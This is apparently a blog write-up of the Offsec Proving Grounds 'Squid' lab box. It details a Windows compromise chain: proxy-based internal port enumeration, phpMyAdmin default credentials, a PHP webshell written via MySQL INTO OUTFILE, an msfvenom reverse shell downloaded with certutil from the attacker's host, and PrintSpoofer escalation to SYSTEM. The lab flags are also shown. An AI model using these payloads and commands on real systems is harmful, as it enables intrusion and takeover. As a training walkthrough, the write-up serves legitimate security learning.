---
layout: post
title: "Offsec Proving Grounds - Squid Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-12
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows]
img: ":2025-12-12-squid/Pasted-image-20251212174446.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Squid — Proving Grounds

**IP:** 192.168.197.189  
**OS:** Windows  
**Stack:** Squid HTTP Proxy 4.14, WAMP, phpMyAdmin, MySQL  
**Vulnerability chain:** Squid proxy → internal port enum (spose) → phpMyAdmin default creds → MySQL INTO OUTFILE webshell → LOCAL SERVICE shell → PrintSpoofer (SeImpersonatePrivilege) → SYSTEM

---

## Overview

Squid will mess with your head if you approach it like a normal box — nmap comes back with one port and you'll wonder if you scanned the right host. That single port is a Squid HTTP proxy, and it's the key to everything: all the interesting services are hiding on localhost behind it. Once you figure out how to see through the proxy, the rest of the chain flows naturally from a misconfigured WAMP stack into a Windows privilege escalation technique that's worth having in your back pocket for any LOCAL SERVICE shell you land.

---

## Reconnaissance

### 2.1 Port Scan

```bash
rustscan -a 192.168.197.189 -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 3128/tcp | HTTP proxy | Squid http proxy 4.14 |

![:img](:2025-12-12-squid/Pasted-image-20251212174446.png)

![:img](:2025-12-12-squid/Pasted-image-20251212180811.png)

Only one port exposed externally. The Squid banner and `http-open-proxy` nmap script output confirmed this is an open HTTP proxy — meaning it will forward requests on behalf of the attacker. Any services bound to localhost on the target are reachable by routing traffic through it.

### 2.2 Service / Web Enumeration

With a proxy in play, the immediate question is what is running behind it. I used **spose** to enumerate open ports on the target's loopback interface through the Squid proxy:

> Tool: https://github.com/aancw/spose

```bash
python3 spose.py --proxy http://192.168.197.189:3128 --target 127.0.0.1
```

```
127.0.0.1 3306 seems OPEN
127.0.0.1 8080 seems OPEN
```

![:img](:2025-12-12-squid/Pasted-image-20251212184423.png)

Two internal services: port 8080 (web) and port 3306 (MySQL). I configured **FoxyProxy** in the browser to route traffic through `192.168.197.189:3128` and browsed to `http://127.0.0.1:8080`.

![:img](:2025-12-12-squid/Pasted-image-20251212201139.png)

The WAMP dashboard loaded. The phpMyAdmin link was accessible directly from the dashboard.

---

## Vulnerability Identification

Two attack surfaces identified:

1. **phpMyAdmin accessible via Squid proxy with default credentials** — the WAMP installation shipped with `root` and an empty password. phpMyAdmin exposes full MySQL administrative access including file write operations.
2. **MySQL `SELECT INTO OUTFILE`** — with write permissions to the WAMP webroot, a PHP webshell can be dropped directly into the document root and executed by requesting it through the proxy.

The combination produces unauthenticated RCE: the proxy unlocks the internal web interface, default credentials provide database access, and `INTO OUTFILE` turns MySQL into a file drop mechanism.

---

## Exploitation

### Step 1: phpMyAdmin Default Credential Access

I browsed to phpMyAdmin via the proxy and logged in using the default WAMP credentials:

| Username | Password |
|----------|----------|
| `root` | *(empty)* |

![:img](:2025-12-12-squid/Pasted-image-20251212202427.png)

![:img](:2025-12-12-squid/Pasted-image-20251212202543.png)

![:img](:2025-12-12-squid/Pasted-image-20251212202557.png)

### Step 2: MySQL INTO OUTFILE — PHP Webshell Drop

From the phpMyAdmin SQL query browser, I wrote a PHP webshell directly to the WAMP document root. MySQL's `INTO OUTFILE` writes query results to a file on disk — when the MySQL service account has write access to the webroot, this becomes a trivial file-drop primitive.

```sql
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE 'C:/wamp/www/shell.php';
```

![:img](:2025-12-12-squid/Pasted-image-20251212202627.png)

I tested RCE by requesting the webshell through the proxy:

```bash
curl "http://127.0.0.1:8080/shell.php?cmd=whoami" --proxy http://192.168.197.189:3128
```

```
nt authority\local service
```

![:img](:2025-12-12-squid/Pasted-image-20251212203657.png)

### Step 3: Reverse Shell via msfvenom Payload

I generated a Windows reverse shell executable and served it over HTTP:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.245 LPORT=443 -f exe -o r1337.exe
python3 -m http.server 80
nc -lvnp 443
```

I transferred the payload to the target via the webshell using certutil:

```bash
curl "http://127.0.0.1:8080/shell.php?cmd=certutil+-urlcache+-split+-f+http://192.168.45.245/r1337.exe+r1337.exe" --proxy http://192.168.197.189:3128
```

![:img](:2025-12-12-squid/Pasted-image-20251212204246.png)

![:img](:2025-12-12-squid/Pasted-image-20251212204320.png)

I triggered execution through the webshell:

```bash
curl "http://127.0.0.1:8080/shell.php?cmd=r1337.exe" --proxy http://192.168.197.189:3128
```

![:img](:2025-12-12-squid/Pasted-image-20251212204751.png)

The connection came back as `nt authority\local service`:

```
PS C:\wamp\www> whoami
nt authority\local service
```

![:img](:2025-12-12-squid/Pasted-image-20251212205046.png)

---

## Post-Exploitation / Local Enumeration

```powershell
whoami /priv
dir C:\
type C:\local.txt
```

The LOCAL SERVICE token was restricted — only three privileges present, with no `SeImpersonatePrivilege`:

```
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State   
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeCreateGlobalPrivilege       Create global objects          Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

`local.txt` was found in the filesystem root:

```
PS C:\wamp\www> dir C:\
...
local.txt

PS C:\wamp\www> type C:\local.txt
c94140832f00c91eb1ba76d92139c1d0
```

![:img](:2025-12-12-squid/Pasted-image-20251212205029.png)

I ran winpeas to enumerate additional paths:

![:img](:2025-12-12-squid/Pasted-image-20251212210233.png)

---

## Privilege Escalation

### 6.1 SYSTEM — PrintSpoofer via SeImpersonatePrivilege (LOCAL SERVICE)

Although `whoami /priv` showed no `SeImpersonatePrivilege`, research by itm4n on LOCAL SERVICE account privilege handling indicates that LOCAL SERVICE processes may still have the privilege available in the token even when the restricted display omits it. PrintSpoofer exploits the Windows Print Spooler named pipe to impersonate SYSTEM using `SeImpersonatePrivilege`.

> Reference: https://itm4n.github.io/localservice-privileges/  
> Tool: https://github.com/itm4n/PrintSpoofer

I transferred PrintSpoofer64.exe to the target:

```bash
python3 -m http.server 80
```

```powershell
certutil -urlcache -f http://192.168.45.245/PrintSpoofer64.exe PrintSpoofer64.exe
```

![:img](:2025-12-12-squid/Pasted-image-20251212211834.png)

```powershell
PrintSpoofer64.exe -i -c cmd
```

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK

C:\Windows\system32> whoami
nt authority\system
```

![:img](:2025-12-12-squid/Pasted-image-20251212212047.png)

---

## Proof

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; ipconfig
```

```
a1d32a304da141ef84f12c351a0f6c05
```

![:img](:2025-12-12-squid/Pasted-image-20251212212148.png)

---

## What I Learned

**What worked:** Using spose to enumerate internal ports through the Squid proxy. Standard nmap returns one port and it's easy to assume the scan is incomplete or the box is misconfigured. Once you treat the proxy as a tunnel into the host's loopback interface, the whole attack surface opens up.

**What I got stuck on:** The stripped LOCAL SERVICE token looked like a dead end — `whoami /priv` showed no `SeImpersonatePrivilege`, which would normally rule out potato-style attacks. Knowing that PrintSpoofer can still recover this privilege from a LOCAL SERVICE context (the token stripping is display-level, not enforcement-level) was what unblocked the escalation.

**Key takeaway:** When you see a proxy port, enumerate what's behind it before moving on. And don't trust `whoami /priv` as the final word on LOCAL SERVICE tokens — run PrintSpoofer anyway and let it confirm what's actually in the token.

---

## References

- spose — https://github.com/aancw/spose
- PrintSpoofer — https://github.com/itm4n/PrintSpoofer
- itm4n LOCAL SERVICE privileges research — https://itm4n.github.io/localservice-privileges/
- Windows Privilege Constants — https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants
- CWE-276: Incorrect Default Permissions
- CWE-521: Weak Password Requirements
